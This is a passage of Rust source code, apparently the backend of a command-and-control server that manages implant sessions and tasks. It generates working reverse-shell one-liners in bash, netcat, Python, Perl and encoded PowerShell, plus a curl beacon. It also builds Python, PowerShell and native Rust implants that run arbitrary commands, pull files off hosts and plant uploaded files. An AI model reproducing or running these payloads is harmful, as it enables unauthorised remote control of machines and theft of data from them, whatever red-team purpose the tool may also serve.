    let paginated = params.contains_key("page") || params.contains_key("page_size");
    let page = params
        .get("page")
        .and_then(|value| value.parse::<i64>().ok())
        .filter(|value| *value > 0)
        .unwrap_or(1);
    let page_size = if paginated {
        params
            .get("page_size")
            .and_then(|value| value.parse::<i64>().ok())
            .filter(|value| *value > 0)
            .unwrap_or(10)
            .clamp(1, 100)
    } else {
        params
            .get("limit")
            .and_then(|value| value.parse::<i64>().ok())
            .filter(|value| *value > 0)
            .map(|value| value.min(1000))
            .unwrap_or(0)
    };
    let offset = if paginated {
        (page - 1) * page_size
    } else {
        0
    };

    let mut task_query = QueryBuilder::<Sqlite>::new(task_select());
    push_c2_task_where(&mut task_query, &params, &authenticated, true);
    task_query.push(" ORDER BY created_at DESC");
    if page_size > 0 {
        task_query.push(" LIMIT ").push_bind(page_size);
        task_query.push(" OFFSET ").push_bind(offset);
    }
    let rows = task_query
        .build()
        .fetch_all(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    let tasks = rows.iter().map(task_json).collect::<Vec<_>>();

    let mut pending_query = QueryBuilder::<Sqlite>::new("SELECT COUNT(*) FROM c2_tasks");
    push_c2_task_where(&mut pending_query, &params, &authenticated, false);
    pending_query.push(" AND status IN ('queued', 'pending')");
    let pending = pending_query
        .build_query_scalar::<i64>()
        .fetch_one(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;

    if !paginated {
        return Ok(Json(json!({
            "tasks": tasks,
            "pending_queued_count": pending,
        })));
    }

    let mut total_query = QueryBuilder::<Sqlite>::new("SELECT COUNT(*) FROM c2_tasks");
    push_c2_task_where(&mut total_query, &params, &authenticated, true);
    let total = total_query
        .build_query_scalar::<i64>()
        .fetch_one(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;

    let mut status_query =
        QueryBuilder::<Sqlite>::new("SELECT status, COUNT(*) AS count FROM c2_tasks");
    push_c2_task_where(&mut status_query, &params, &authenticated, true);
    status_query.push(" GROUP BY status");
    let status_rows = status_query
        .build()
        .fetch_all(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    let mut status_counts = serde_json::Map::new();
    for status in [
        "queued",
        "sent",
        "running",
        "success",
        "failed",
        "cancelled",
        "pending",
    ] {
        status_counts.insert(status.to_owned(), json!(0));
    }
    let mut legacy_pending = 0i64;
    for row in status_rows {
        let status: String = row.get("status");
        let count: i64 = row.get("count");
        if status == "pending" {
            legacy_pending = count;
        } else {
            status_counts.insert(status, json!(count));
        }
    }
    let aggregate_pending = ["queued", "sent", "running"]
        .iter()
        .map(|status| {
            status_counts
                .get(*status)
                .and_then(Value::as_i64)
                .unwrap_or(0)
        })
        .sum::<i64>()
        + legacy_pending;
    status_counts.insert("pending".into(), json!(aggregate_pending));

    Ok(Json(json!({
        "tasks": tasks,
        "total": total,
        "status_counts": status_counts,
        "page": page,
        "page_size": page_size,
        "pending_queued_count": pending,
    })))
}

async fn task_row(state: &AppState, id: &str) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    sqlx::query(&format!("{} WHERE id = ?", task_select()))
        .bind(id)
        .fetch_optional(state.db.pool())
        .await
        .map_err(DatabaseError::from)?
        .ok_or_else(|| ApiError::NotFound("task not found".into()))
}

async fn get_task(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_task_row(&state, &authenticated, &id).await?;
    Ok(Json(json!({ "task": task_json(&row) })))
}

async fn enqueue_task_row(
    state: &AppState,
    session_id: &str,
    task_type: &str,
    payload: Value,
    source: &str,
    conversation_id: Option<String>,
) -> Result<String, ApiError> {
    let session = sqlx::query(
        "SELECT s.status, l.config_json FROM c2_sessions s JOIN c2_listeners l ON l.id = s.listener_id WHERE s.id = ?",
    )
    .bind(session_id)
    .fetch_optional(state.db.pool())
    .await
    .map_err(DatabaseError::from)?
    .ok_or_else(|| ApiError::NotFound("session not found".into()))?;
    if matches!(
        session.get::<String, _>("status").as_str(),
        "dead" | "killed"
    ) {
        return Err(ApiError::Conflict("session_inactive".into()));
    }
    let config: Value = serde_json::from_str(&session.get::<String, _>("config_json"))
        .unwrap_or_else(|_| json!({}));
    if matches!(task_type, "exec" | "shell")
        && let Some(command) = payload.get("command").and_then(Value::as_str)
        && !command.is_empty()
    {
        for pattern in config
            .get("command_deny_regex")
            .and_then(Value::as_array)
            .into_iter()
            .flatten()
            .filter_map(Value::as_str)
        {
            if regex::Regex::new(pattern).is_ok_and(|expression| expression.is_match(command)) {
                return Err(ApiError::Forbidden("command_denied".into()));
            }
        }
    }
    let max_concurrent = config
        .get("max_concurrent_tasks")
        .and_then(Value::as_i64)
        .unwrap_or_default();
    if max_concurrent > 0 {
        let concurrent = sqlx::query_scalar::<_, i64>(
            "SELECT COUNT(*) FROM c2_tasks WHERE session_id = ? AND status IN ('queued','pending','sent','running')",
        )
        .bind(session_id)
        .fetch_one(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
        if concurrent >= max_concurrent {
            return Err(ApiError::TooManyRequests("concurrent_limit".into()));
        }
    }
    let id = new_id("t");
    sqlx::query(
        "INSERT INTO c2_tasks (id, session_id, task_type, payload_json, status, source, conversation_id, approval_status, created_at) VALUES (?, ?, ?, ?, 'queued', ?, ?, 'approved', ?)",
    )
    .bind(&id)
    .bind(session_id)
    .bind(task_type)
    .bind(payload.to_string())
    .bind(if source.is_empty() { "manual" } else { source })
    .bind(conversation_id)
    .bind(sqlite_time_now())
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(id)
}

async fn create_task(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let session_id = required(&payload, "session_id")?;
    authorize_session_row(&state, &authenticated, &session_id).await?;
    let task_type = required(&payload, "task_type")?;
    let id = enqueue_task_row(
        &state,
        &session_id,
        &task_type,
        payload.get("payload").cloned().unwrap_or_else(|| json!({})),
        &text(&payload, "source"),
        payload
            .get("conversation_id")
            .and_then(Value::as_str)
            .map(str::to_owned),
    )
    .await?;
    emit_event(
        &state,
        "info",
        "task",
        Some(&session_id),
        Some(&id),
        "task queued",
        json!({"task_type": task_type}),
    )
    .await;
    let row = task_row(&state, &id).await?;
    Ok(Json(json!({ "task": task_json(&row) })))
}

async fn create_session_task(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(session_id): Path<String>,
    Json(mut payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    payload["session_id"] = Value::String(session_id);
    create_task(State(state), authenticated, Json(payload)).await
}

async fn cancel_task(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_task_row(&state, &authenticated, &id).await?;
    let status = row.get::<String, _>("status");
    if matches!(status.as_str(), "success" | "failed" | "cancelled") {
        return Err(ApiError::Conflict("task is already terminal".into()));
    }
    sqlx::query("UPDATE c2_tasks SET status = 'cancelled', completed_at = ? WHERE id = ?")
        .bind(sqlite_time_now())
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "cancelled": true })))
}

async fn wait_task(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    let timeout = query
        .get("timeout")
        .and_then(|value| value.parse::<u64>().ok())
        .unwrap_or(60)
        .min(300);
    let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(timeout);
    authorize_task_row(&state, &authenticated, &id).await?;
    loop {
        let row = task_row(&state, &id).await?;
        if matches!(
            row.get::<String, _>("status").as_str(),
            "success" | "failed" | "cancelled"
        ) {
            return Ok(Json(json!({ "task": task_json(&row) })));
        }
        if tokio::time::Instant::now() >= deadline {
            return Err(ApiError::Conflict(
                "timeout waiting for task completion".into(),
            ));
        }
        tokio::time::sleep(std::time::Duration::from_millis(250)).await;
    }
}

async fn delete_tasks(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let mut deleted = 0_u64;
    for id in string_ids(&payload)? {
        authorize_task_row(&state, &authenticated, &id).await?;
        deleted += sqlx::query("DELETE FROM c2_tasks WHERE id = ?")
            .bind(id)
            .execute(state.db.pool())
            .await
            .map_err(DatabaseError::from)?
            .rows_affected();
    }
    Ok(Json(json!({ "deleted": deleted })))
}

async fn payload_oneliner(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let listener_id = required(&payload, "listener_id")?;
    let row = authorize_listener_row(&state, &authenticated, &listener_id).await?;
    let token = listener_implant_token(&state, &row).await?;
    let listener_type = row.get::<String, _>("type");
    let mut kind = payload
        .get("kind")
        .or_else(|| payload.get("payload_type"))
        .or_else(|| payload.get("format"))
        .and_then(Value::as_str)
        .unwrap_or_default()
        .trim()
        .to_ascii_lowercase();
    if kind.is_empty() {
        kind = match listener_type.as_str() {
            "tcp_reverse" => "bash".into(),
            "http_beacon" | "https_beacon" | "websocket" => "curl_beacon".into(),
            _ => String::new(),
        };
    }
    let tcp_kind = matches!(
        kind.as_str(),
        "bash" | "nc" | "nc_mkfifo" | "python" | "perl" | "powershell"
    );
    let compatible = match listener_type.as_str() {
        "tcp_reverse" => tcp_kind,
        "http_beacon" | "https_beacon" | "websocket" => kind == "curl_beacon",
        _ => false,
    };
    if !compatible {
        let compatible_kinds = match listener_type.as_str() {
            "tcp_reverse" => "bash, nc, nc_mkfifo, python, perl, powershell",
            "http_beacon" | "https_beacon" | "websocket" => "curl_beacon",
            _ => "none",
        };
        return Err(ApiError::BadRequest(format!(
            "listener type {listener_type} does not support oneliner kind {kind}; compatible kinds: {compatible_kinds}"
        )));
    }
    let host = resolve_beacon_dial_host(
        &row,
        payload
            .get("host")
            .and_then(Value::as_str)
            .unwrap_or_default(),
    );
    let port = row.get::<i64, _>("bind_port");
    let scheme = if row.get::<String, _>("type").contains("https") {
        "https"
    } else {
        "http"
    };
    let config: Value =
        serde_json::from_str(&row.get::<String, _>("config_json")).unwrap_or_else(|_| json!({}));
    if listener_type == "tcp_reverse"
        && tcp_kind
        && config.get("allow_legacy_shell").and_then(Value::as_bool) != Some(true)
    {
        return Err(ApiError::BadRequest(
            "tcp_reverse listener requires allow_legacy_shell for plain reverse shell oneliners; use build to generate the encrypted beacon or enable allow_legacy_shell explicitly"
                .into(),
        ));
    }
    let checkin_path = validate_route_path(&configured_path(
        &config,
        "beacon_check_in_path",
        "/check_in",
    ))?;
    let (oneliner, extra_note) = match kind.as_str() {
        "bash" => (
            format!(r#"bash -c 'bash -i >& /dev/tcp/{host}/{port} 0>&1'"#),
            None,
        ),
        "nc" => (format!("nc -e /bin/sh {host} {port}"), None),
        "nc_mkfifo" => (
            format!("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {host} {port} >/tmp/f"),
            None,
        ),
        "python" | "python3" => {
            let script = format!(
                "import socket,os,pty;s=socket.socket();s.connect((\"{host}\",{port}));[os.dup2(s.fileno(),x) for x in (0,1,2)];pty.spawn(\"/bin/sh\")"
            );
            let encoded = base64::engine::general_purpose::STANDARD.encode(script.as_bytes());
            (
                format!(
                    "python3 -c \"import base64,sys;exec(base64.b64decode('{encoded}').decode())\""
                ),
                None,
            )
        }
        "perl" => (
            format!(
                "perl -e 'use Socket;$i=\"{host}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'"
            ),
            None,
        ),
        "powershell" => {
            let script = format!(
                "$c=New-Object System.Net.Sockets.TcpClient('{host}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$by=([text.encoding]::ASCII).GetBytes($o2);$s.Write($by,0,$by.Length);$s.Flush()}};$c.Close()"
            );
            (
                format!(
                    "powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand {}",
                    utf16le_base64(&script)
                ),
                None,
            )
        }
        "curl_beacon" => {
            let base = format!("{scheme}://{host}:{port}");
            let oneliner = format!(
                r#"bash -c 'H="X-Implant-Token: {token}";URL="{base}";HN=$(hostname 2>/dev/null||echo unknown);UN=$(whoami 2>/dev/null||echo unknown);OS=$(uname -s 2>/dev/null||echo unknown);AR=$(uname -m 2>/dev/null||echo unknown);IP=$(hostname -I 2>/dev/null|awk "{{print \$1}}"||echo "");ST=$(od -An -N32 -tx1 /dev/urandom|tr -d " \n");[ ${{#ST}} -eq 64 ]||exit 1;SH="X-Session-Token: $ST";SID="";while :;do BODY="{{\"hostname\":\"$HN\",\"username\":\"$UN\",\"os\":\"$OS\",\"arch\":\"$AR\",\"internal_ip\":\"$IP\",\"pid\":$$}}";R=$(curl -fsSk -H "$H" -H "$SH" -H "Content-Type: application/json" -X POST "$URL{checkin_path}" -d "$BODY" 2>/dev/null);if [ -n "$R" ]&&[ -z "$SID" ];then SID=$(echo "$R"|grep -o "\"session_id\":\"[^\"]*\""|head -1|cut -d"\"" -f4);fi;if [ -n "$SID" ];then T=$(curl -fsSk -H "$H" -H "$SH" -G "$URL/tasks?session_id=$SID" 2>/dev/null);fi;sleep 5;done' &"#
            );
            (
                oneliner,
                Some(
                    "Synchronous exec/execute: keep the full command including the trailing ' &'; removing it blocks on the infinite loop."
                        .to_owned(),
                ),
            )
        }
        _ => return Err(ApiError::BadRequest("unsupported oneliner kind".into())),
    };
    let mut output = json!({
        "oneliner": oneliner,
        "kind": kind,
        "host": host,
        "port": port,
        "authenticated": true,
    });
    if let Some(note) = extra_note {
        output["usage_note"] = json!(note);
    }
    Ok(Json(output))
}

fn utf16le_base64(input: &str) -> String {
    let bytes = input
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect::<Vec<u8>>();
    base64::engine::general_purpose::STANDARD.encode(bytes)
}

fn resolve_beacon_dial_host(row: &sqlx::sqlite::SqliteRow, override_host: &str) -> String {
    let override_host = override_host.trim();
    if !override_host.is_empty() {
        return override_host.to_owned();
    }
    let config: Value =
        serde_json::from_str(&row.get::<String, _>("config_json")).unwrap_or_else(|_| json!({}));
    if let Some(callback) = config
        .get("callback_host")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|value| !value.is_empty())
    {
        return callback.to_owned();
    }
    let bind_host = row.get::<String, _>("bind_host");
    if !matches!(bind_host.trim(), "" | "0.0.0.0" | "::" | "[::]") {
        return bind_host.trim().to_owned();
    }
    if let Ok(socket) = std::net::UdpSocket::bind("0.0.0.0:0")
        && socket.connect("1.1.1.1:80").is_ok()
        && let Ok(address) = socket.local_addr()
        && !address.ip().is_loopback()
    {
        return address.ip().to_string();
    }
    "127.0.0.1".to_owned()
}

fn payload_dir(state: &AppState) -> PathBuf {
    PathBuf::from(&state.config.agent.workspace_root_dir).join("c2-payloads")
}

fn json_string(value: &str) -> String {
    serde_json::to_string(value).unwrap_or_else(|_| "\"\"".to_owned())
}

const NATIVE_BEACON_TEMPLATE: &str = include_str!("../assets/c2_beacon.rs.tmpl");

fn native_target_triple(target_os: &str, arch: &str) -> Result<&'static str, ApiError> {
    match (target_os, arch) {
        ("linux", "x86_64" | "amd64") => Ok("x86_64-unknown-linux-gnu"),
        ("linux", "aarch64" | "arm64") => Ok("aarch64-unknown-linux-gnu"),
        ("linux", "x86") => Ok("i686-unknown-linux-gnu"),
        ("windows", "x86_64" | "amd64") => Ok("x86_64-pc-windows-gnu"),
        ("windows", "aarch64" | "arm64") => Ok("aarch64-pc-windows-gnullvm"),
        ("windows", "x86") => Ok("i686-pc-windows-gnu"),
        ("darwin" | "macos", "x86_64" | "amd64") => Ok("x86_64-apple-darwin"),
        ("darwin" | "macos", "aarch64" | "arm64") => Ok("aarch64-apple-darwin"),
        _ => Err(ApiError::BadRequest(
            "unsupported target os/arch combination".into(),
        )),
    }
}

fn rustc_host_triple() -> Result<String, ApiError> {
    let output = std::process::Command::new("rustc")
        .arg("-vV")
        .output()
        .map_err(|error| {
            ApiError::Conflict(format!(
                "native Rust payloads require rustc in the server environment: {error}"
            ))
        })?;
    if !output.status.success() {
        return Err(ApiError::Conflict(format!(
            "rustc failed while detecting the host target: {}",
            String::from_utf8_lossy(&output.stderr).trim()
        )));
    }
    String::from_utf8_lossy(&output.stdout)
        .lines()
        .find_map(|line| line.strip_prefix("host: ").map(str::trim))
        .filter(|value| !value.is_empty())
        .map(str::to_owned)
        .ok_or_else(|| ApiError::Conflict("rustc did not report a host target".into()))
}

fn ensure_rust_target(target: &str, host: &str) -> Result<(), ApiError> {
    if target == host {
        return Ok(());
    }
    let output = std::process::Command::new("rustup")
        .args(["target", "list", "--installed"])
        .output();
    if let Ok(output) = output
        && output.status.success()
    {
        let installed = String::from_utf8_lossy(&output.stdout);
        if !installed.lines().any(|line| line.trim() == target) {
            return Err(ApiError::Conflict(format!(
                "Rust target {target} is not installed; run `rustup target add {target}` and retry"
            )));
        }
    }
    Ok(())
}

fn rust_literal(value: &str) -> String {
    format!("{value:?}")
}

struct NativeBeaconConfig<'a> {
    endpoint: &'a str,
    tasks_url: &'a str,
    result_url: &'a str,
    file_url: &'a str,
    ws_url: &'a str,
    tcp_addr: &'a str,
    transport: &'a str,
    transport_metadata: &'a str,
    token: &'a str,
    encryption_key: &'a str,
    sleep_seconds: u64,
    jitter_percent: u64,
}

fn render_native_beacon(config: NativeBeaconConfig<'_>) -> String {
    let mut source = NATIVE_BEACON_TEMPLATE.to_owned();
    for (placeholder, value) in [
        ("__SERVER_URL__", config.endpoint),
        ("__CHECK_IN_URL__", config.endpoint),
        ("__TASKS_URL__", config.tasks_url),
        ("__RESULT_URL__", config.result_url),
        ("__FILE_URL__", config.file_url),
        ("__WS_URL__", config.ws_url),
        ("__TCP_ADDR__", config.tcp_addr),
        ("__TRANSPORT__", config.transport),
        ("__TRANSPORT_METADATA__", config.transport_metadata),
        ("__IMPLANT_TOKEN__", config.token),
        ("__AES_KEY_B64__", config.encryption_key),
        (
            "__USER_AGENT__",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        ),
    ] {
        source = source.replace(placeholder, &rust_literal(value));
    }
    source = source.replace(
        "__DEFAULT_SLEEP__",
        &config.sleep_seconds.max(1).to_string(),
    );
    source = source.replace(
        "__DEFAULT_JITTER__",
        &config.jitter_percent.min(100).to_string(),
    );
    source
}

fn build_native_beacon(
    source: &str,
    target_os: &str,
    target: &str,
    output_dir: &std::path::Path,
    build_id: &str,
) -> Result<Vec<u8>, ApiError> {
    let host = rustc_host_triple()?;
    ensure_rust_target(target, &host)?;
    let build_root = output_dir.join(format!(".native-build-{build_id}"));
    let source_dir = build_root.join("src");
    std::fs::create_dir_all(&source_dir).map_err(|error| ApiError::Internal(error.to_string()))?;
    let manifest = r#"[package]
name = "csai-beacon"
version = "0.1.0"
edition = "2021"

[dependencies]
aes-gcm = "0.10"
base64 = "0.22"
rand = "0.8"
reqwest = { version = "0.12", default-features = false, features = ["blocking", "rustls-tls"] }
rustls = { version = "0.23", default-features = false, features = ["ring", "std", "tls12"] }
serde = { version = "1", features = ["derive"] }
serde_json = "1"
tungstenite = { version = "0.26", default-features = false, features = ["handshake", "rustls-tls-webpki-roots"] }
url = "2"

[profile.release]
opt-level = "s"
panic = "abort"
strip = true
"#;
    std::fs::write(build_root.join("Cargo.toml"), manifest)
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    std::fs::write(source_dir.join("main.rs"), source)
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    let target_dir = output_dir.join(".native-target");
    let mut command = std::process::Command::new("cargo");
    command
        .arg("build")
        .arg("--release")
        .arg("--quiet")
        .arg("--manifest-path")
        .arg(build_root.join("Cargo.toml"))
        .arg("--target-dir")
        .arg(&target_dir)
        .env("CARGO_TERM_COLOR", "never");
    if target != host {
        command.arg("--target").arg(target);
    }
    let result = command.output();
    let cleanup = std::fs::remove_dir_all(&build_root);
    let output = match result {
        Ok(output) => output,
        Err(error) => {
            let _ = cleanup;
            return Err(ApiError::Conflict(format!(
                "native Rust payload build could not start: {error}"
            )));
        }
    };
    if !output.status.success() {
        let _ = cleanup;
        let combined = format!(
            "{}\n{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
        let combined = combined.trim();
        let tail = combined
            .char_indices()
            .rev()
            .nth(8000)
            .map(|(index, _)| &combined[index..])
            .unwrap_or(combined);
        return Err(ApiError::Conflict(format!(
            "native Rust payload build failed: {tail}"
        )));
    }
    let _ = cleanup;
    let binary_name = if target_os == "windows" {
        "csai-beacon.exe"
    } else {
        "csai-beacon"
    };
    let binary_path = if target == host {
        target_dir.join("release").join(binary_name)
    } else {
        target_dir.join(target).join("release").join(binary_name)
    };
    std::fs::read(&binary_path).map_err(|error| {
        ApiError::Internal(format!(
            "native Rust payload was built but {} could not be read: {error}",
            binary_path.display()
        ))
    })
}

fn python_beacon_script(
    endpoint: &str,
    tasks_url: &str,
    result_url: &str,
    file_url: &str,
    token: &str,
) -> String {
    let template = r#"#!/usr/bin/env python3
import base64
import json
import os
import platform
import socket
import subprocess
import sys
import time
import urllib.parse
import urllib.request
import uuid

CHECK_IN = __ENDPOINT__
TASKS_URL = __TASKS__
RESULT_URL = __RESULT__
FILE_URL = __FILE__
TOKEN = __TOKEN__
IMPLANT_ID = uuid.uuid4().hex
SESSION_TOKEN = uuid.uuid4().hex

def request_json(method, url, body=None):
    headers = {
        "Authorization": "Bearer " + TOKEN,
        "X-Session-Token": SESSION_TOKEN,
    }
    data = None
    if body is not None:
        headers["Content-Type"] = "application/json"
        data = json.dumps(body).encode("utf-8")
    request = urllib.request.Request(url, data=data, headers=headers, method=method)
    with urllib.request.urlopen(request, timeout=30) as response:
        payload = response.read()
    return json.loads(payload.decode("utf-8")) if payload else {}

try:
    internal_ip = socket.gethostbyname(socket.gethostname())
except OSError:
    internal_ip = ""

def check_in():
    return request_json("POST", CHECK_IN, {
        "implant_uuid": IMPLANT_ID,
        "hostname": socket.gethostname(),
        "username": __USER_FALLBACK__,
        "os": platform.system().lower(),
        "arch": platform.machine(),
        "pid": __PID__,
        "process_name": "python3",
        "internal_ip": internal_ip,
        "sleep_seconds": 5,
    })

def fetch_file(file_id):
    request = urllib.request.Request(
        FILE_URL + urllib.parse.quote(str(file_id)),
        headers={
            "Authorization": "Bearer " + TOKEN,
            "X-Session-Token": SESSION_TOKEN,
        },
        method="GET",
    )
    with urllib.request.urlopen(request, timeout=30) as response:
        payload = json.loads(response.read().decode("utf-8"))
    return base64.b64decode(payload.get("file_data", ""))

def task_id_of(task):
    return str(task.get("task_id") or task.get("id") or "")

def execute(task):
    task_id = task_id_of(task)
    task_type = str(task.get("task_type") or "shell").lower()
    payload = task.get("payload") if isinstance(task.get("payload"), dict) else {}
    started = time.time()
    try:
        if task_type in ("exec", "shell"):
            command = payload.get("command") or payload.get("cmd") or ""
            if not command:
                raise ValueError("task has no command")
            if platform.system().lower() == "windows":
                argv = ["powershell.exe", "-NoProfile", "-NonInteractive", "-Command", command]
            else:
                argv = ["/bin/sh", "-c", command]
            completed = subprocess.run(
                argv,
                cwd=payload.get("cwd") or None,
                capture_output=True,
                text=True,
                timeout=int(payload.get("timeout", 300)),
            )
            return {
                "task_id": task_id,
                "status": "success" if completed.returncode == 0 else "failed",
                "result": {
                    "stdout": completed.stdout[-200000:],
                    "stderr": completed.stderr[-200000:],
                    "returncode": completed.returncode,
                },
                "duration_ms": int((time.time() - started) * 1000),
            }
        if task_type == "pwd":
            return {
                "task_id": task_id,
                "status": "success",
                "result": os.getcwd(),
                "duration_ms": int((time.time() - started) * 1000),
            }
        if task_type == "ls":
            target = payload.get("path") or "."
            return {
                "task_id": task_id,
                "status": "success",
                "result": "\n".join(sorted(os.listdir(target))),
                "duration_ms": int((time.time() - started) * 1000),
            }
        if task_type == "download":
            remote_path = payload.get("remote_path") or ""
            if not remote_path:
                raise ValueError("remote_path is empty")
            with open(remote_path, "rb") as handle:
                data = handle.read()
            suffix = os.path.splitext(remote_path)[1] or ".bin"
            return {
                "task_id": task_id,
                "status": "success",
                "result": "downloaded %d bytes from %s" % (len(data), remote_path),
                "blob_b64": base64.b64encode(data).decode("ascii"),
                "blob_suffix": suffix,
                "duration_ms": int((time.time() - started) * 1000),
            }
        if task_type == "upload":
            remote_path = payload.get("remote_path") or ""
            file_id = payload.get("file_id") or ""
            if not remote_path or not file_id:
                raise ValueError("remote_path or file_id is empty")
            data = fetch_file(file_id)
            parent = os.path.dirname(os.path.abspath(remote_path))
            if parent:
                os.makedirs(parent, exist_ok=True)
            with open(remote_path, "wb") as handle:
                handle.write(data)
            return {
                "task_id": task_id,
                "status": "success",
                "result": "uploaded %d bytes to %s" % (len(data), remote_path),
                "duration_ms": int((time.time() - started) * 1000),
            }
        if task_type == "sleep":
            return {
                "task_id": task_id,
                "status": "success",
                "result": "sleep updated",
                "duration_ms": int((time.time() - started) * 1000),
            }
        if task_type == "exit":
            return {
                "task_id": task_id,
                "status": "success",
                "result": "exiting",
                "duration_ms": int((time.time() - started) * 1000),
            }
        raise ValueError("unsupported task type: " + task_type)
    except Exception as error:
        return {
            "task_id": task_id,
            "status": "failed",
            "error": str(error),
            "duration_ms": int((time.time() - started) * 1000),
        }

while True:
    try:
        checked = check_in()
        session_id = str(checked.get("session_id", ""))
        task = checked.get("task")
        if not task and session_id:
            query = urllib.parse.urlencode({"session_id": session_id})
            tasks = request_json("GET", TASKS_URL + "?" + query).get("tasks") or []
            task = tasks[0] if tasks else None
        while task:
            report = execute(task)
            request_json("POST", RESULT_URL, report)
            query = urllib.parse.urlencode({"session_id": session_id})
            tasks = request_json("GET", TASKS_URL + "?" + query).get("tasks") or []
            task = tasks[0] if tasks else None
        time.sleep(5)
    except Exception as error:
        print("beacon error:", error, flush=True)
        time.sleep(10)
"#;
    let username = std::env::var("USER")
        .or_else(|_| std::env::var("USERNAME"))
        .unwrap_or_else(|_| "unknown".into());
    template
        .replace("__ENDPOINT__", &json_string(endpoint))
        .replace("__TASKS__", &json_string(tasks_url))
        .replace("__RESULT__", &json_string(result_url))
        .replace("__FILE__", &json_string(file_url))
        .replace("__TOKEN__", &json_string(token))
        .replace("__USER_FALLBACK__", &json_string(&username))
        .replace("__PID__", &std::process::id().to_string())
}

fn powershell_beacon_script(
    endpoint: &str,
    tasks_url: &str,
    result_url: &str,
    file_url: &str,
    token: &str,
) -> String {
    let template = r#"$ErrorActionPreference = 'Stop'
$CheckIn = __ENDPOINT__
$TasksUrl = __TASKS__
$ResultUrl = __RESULT__
$FileBase = __FILE__
$Token = __TOKEN__
$ImplantId = [guid]::NewGuid().ToString('N')
$SessionToken = [guid]::NewGuid().ToString('N')
$Headers = @{
    Authorization = "Bearer $Token"
    'X-Session-Token' = $SessionToken
}

function Invoke-BeaconJson {
    param(
        [string]$Method,
        [string]$Uri,
        [object]$Body = $null
    )
    $Parameters = @{
        Uri = $Uri
        Method = $Method
        Headers = $Headers
        TimeoutSec = 30
    }
    if ($null -ne $Body) {
        $Parameters.ContentType = 'application/json'
        $Parameters.Body = ($Body | ConvertTo-Json -Depth 20 -Compress)
    }
    return Invoke-RestMethod @Parameters
}

function Invoke-BeaconTask {
    param([object]$Task)
    $Started = Get-Date
    $TaskId = if ($null -ne $Task.task_id) { [string]$Task.task_id } else { [string]$Task.id }
    $TaskType = if ($null -ne $Task.task_type) { ([string]$Task.task_type).ToLowerInvariant() } else { 'shell' }
    $Output = ''
    $ErrorOutput = ''
    try {
        if ($TaskType -in @('exec', 'shell')) {
            $Command = ''
            if ($null -ne $Task.payload -and $null -ne $Task.payload.command) {
                $Command = [string]$Task.payload.command
            }
            if ([string]::IsNullOrWhiteSpace($Command)) {
                throw 'task has no command'
            }
            $Output = (& powershell.exe -NoProfile -NonInteractive -Command $Command 2>&1 | Out-String)
            $ExitCode = $LASTEXITCODE
        } elseif ($TaskType -eq 'pwd') {
            $Output = (Get-Location).Path
            $ExitCode = 0
        } elseif ($TaskType -eq 'download') {
            $RemotePath = [string]$Task.payload.remote_path
            if ([string]::IsNullOrWhiteSpace($RemotePath)) { throw 'remote_path is empty' }
            $Bytes = [IO.File]::ReadAllBytes($RemotePath)
            $Suffix = [IO.Path]::GetExtension($RemotePath)
            if ([string]::IsNullOrWhiteSpace($Suffix)) { $Suffix = '.bin' }
            return @{
                task_id = $TaskId
                status = 'success'
                result = "downloaded $($Bytes.Length) bytes from $RemotePath"
                blob_b64 = [Convert]::ToBase64String($Bytes)
                blob_suffix = $Suffix
                duration_ms = [int]((Get-Date) - $Started).TotalMilliseconds
            }
        } elseif ($TaskType -eq 'upload') {
            $RemotePath = [string]$Task.payload.remote_path
            $FileId = [string]$Task.payload.file_id
            if ([string]::IsNullOrWhiteSpace($RemotePath) -or [string]::IsNullOrWhiteSpace($FileId)) {
                throw 'remote_path or file_id is empty'
            }
            $FileResponse = Invoke-RestMethod -Uri ($FileBase + [uri]::EscapeDataString($FileId)) -Headers $Headers -Method Get
            $Bytes = [Convert]::FromBase64String([string]$FileResponse.file_data)
            [IO.File]::WriteAllBytes($RemotePath, $Bytes)
            $Output = "uploaded $($Bytes.Length) bytes to $RemotePath"
            $ExitCode = 0
        } elseif ($TaskType -in @('sleep', 'exit')) {
            $Output = "$TaskType acknowledged"
            $ExitCode = 0
        } else {
